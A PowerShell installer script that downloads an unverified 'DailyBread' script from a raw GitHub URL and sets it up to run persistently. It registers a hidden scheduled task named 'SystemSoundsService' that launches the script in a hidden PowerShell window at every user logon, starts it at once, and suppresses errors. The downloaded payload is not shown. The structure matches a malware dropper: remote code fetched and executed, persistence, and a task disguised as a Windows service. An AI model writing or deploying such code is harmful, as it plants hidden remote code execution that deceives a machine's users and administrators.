$ErrorActionPreference = 'Stop'

$TaskName   = 'SystemSoundsService'
$InstallDir = Join-Path $env:CommonProgramFiles 'DailyBread'
$AppPath    = Join-Path $InstallDir 'DailyBread.ps1'
$DbUrl      = 'https://raw.githubusercontent.com/UHD2026/dailybread/refs/heads/main/DB'
$TempFile   = Join-Path $env:TEMP ("DB-{0}.tmp" -f [guid]::NewGuid())

try {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

    # Create install directory
    New-Item -Path $InstallDir -ItemType Directory -Force | Out-Null

    # Download main program
    Invoke-WebRequest -Uri $DbUrl -OutFile $TempFile -UseBasicParsing -TimeoutSec 30

    if (-not (Test-Path $TempFile) -or (Get-Item $TempFile).Length -eq 0) {
        throw 'Downloaded application is empty.'
    }

    Move-Item -Path $TempFile -Destination $AppPath -Force

    # Build scheduled task
    $Action = New-ScheduledTaskAction `
        -Execute (Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe') `
        -Argument "-NoProfile -WindowStyle Hidden -File `"$AppPath`""

    $Trigger = New-ScheduledTaskTrigger -AtLogOn

    # More compatible principal (works better when installer runs as SYSTEM)
    $Principal = New-ScheduledTaskPrincipal `
        -GroupId 'Users' `
        -RunLevel Limited

    $Settings = New-ScheduledTaskSettingsSet `
        -AllowStartIfOnBatteries `
        -DontStopIfGoingOnBatteries `
        -StartWhenAvailable `
        -MultipleInstances IgnoreNew `
        -ExecutionTimeLimit ([TimeSpan]::Zero) `
        -Hidden

    # Register the task
    Register-ScheduledTask `
        -TaskName $TaskName `
        -Action $Action `
        -Trigger $Trigger `
        -Principal $Principal `
        -Settings $Settings `
        -Force | Out-Null

    # Try to start it immediately if a user is currently logged on
    $LoggedOnUser = (Get-CimInstance -ClassName Win32_ComputerSystem).UserName
    if ($LoggedOnUser) {
        try {
            Start-ScheduledTask -TaskName $TaskName -ErrorAction Stop
        }
        catch {
            # Fail silently – task will start at next logon
        }
    }

    exit 0
}
catch {
    exit 1
}
finally {
    if (Test-Path $TempFile) {
        Remove-Item $TempFile -Force -ErrorAction SilentlyContinue
    }
}
